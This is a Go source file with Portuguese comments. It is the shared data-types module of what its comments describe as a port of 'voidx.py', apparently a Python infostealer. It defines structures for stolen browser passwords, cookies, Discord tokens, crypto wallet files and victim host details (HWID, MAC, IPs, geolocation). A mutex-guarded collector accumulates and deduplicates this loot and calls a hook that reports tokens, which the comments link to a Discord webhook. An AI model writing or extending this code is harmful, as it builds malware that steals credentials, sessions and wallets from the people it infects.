package types

import "sync"

type Credential struct {
	Browser, Profile, URL, Username, Password string
}

type Cookie struct {
	Browser, Profile, Host, Name, Value, Path string
	Expires                                   int64
}

type Token struct {
	Browser, Profile, Token string
}

type WalletFile struct {
	Name, Path string
	Data       []byte
}

// SystemInfo espelha os campos montados por globalInfo()/Gather() no voidx.py.
// Country/CountryCode/State vêm de FetchGeo (geolocation-db), não de Gather síncrono.
type SystemInfo struct {
	Username, Hostname, HWID, MAC, LocalIP, PublicIP string
	Country, CountryCode, State                      string
	OS                                               string
}

// Reporter é o hook de report de token (equivale a upl05dT4k31). Setado uma
// vez por main; permite que ExtractBrowserTokens/ExtractDiscordTokens chamem
// discord.Report sem carregar ctx/webhook/globalInfo nas assinaturas exigidas.
type Reporter func(tok, path string)

// Collector é o único estado compartilhado (mutex). Espelha os acumuladores
// globais do voidx.py (P4ssw, C00k13, T0k3ns e o dedup "token já visto").
type Collector struct {
	mu     sync.Mutex
	creds  []Credential
	cooks  []Cookie
	toks   []Token
	seen   map[string]struct{} // T0k3ns: tokens já reportados
	report Reporter
}

// SetReporter instala o hook de report de token (nil = sem report).
func (c *Collector) SetReporter(r Reporter) {
	c.mu.Lock()
	c.report = r
	c.mu.Unlock()
}

// SendReport dispara o hook de report, se instalado.
func (c *Collector) SendReport(tok, path string) {
	c.mu.Lock()
	r := c.report
	c.mu.Unlock()
	if r != nil {
		r(tok, path)
	}
}

func (c *Collector) AddCred(x Credential) {
	c.mu.Lock()
	c.creds = append(c.creds, x)
	c.mu.Unlock()
}

func (c *Collector) AddCookie(x Cookie) {
	c.mu.Lock()
	c.cooks = append(c.cooks, x)
	c.mu.Unlock()
}

func (c *Collector) AddToken(x Token) {
	c.mu.Lock()
	c.toks = append(c.toks, x)
	c.mu.Unlock()
}

// MarkToken registra tok e retorna true se ele ainda não havia sido visto.
// Substitui o `if not t0k3n in T0k3ns` do voidx.py (dedup global de token).
//
// NOTA: voidx.py deduplica com `if not t0k3n in T0k3ns` (substring em string
// concatenada) — bug que rejeita tokens com prefixo já visto. Go usa map
// (dedup exato). Divergência intencional: colisão prática ~0, efeito é perder
// token (não vazar). Reportado em auditoria 3.8.
func (c *Collector) MarkToken(tok string) bool {
	c.mu.Lock()
	defer c.mu.Unlock()
	if c.seen == nil {
		c.seen = make(map[string]struct{})
	}
	if _, ok := c.seen[tok]; ok {
		return false
	}
	c.seen[tok] = struct{}{}
	return true
}

func (c *Collector) Snapshot() ([]Credential, []Cookie, []Token) {
	c.mu.Lock()
	defer c.mu.Unlock()
	return append([]Credential(nil), c.creds...),
		append([]Cookie(nil), c.cooks...),
		append([]Token(nil), c.toks...)
}
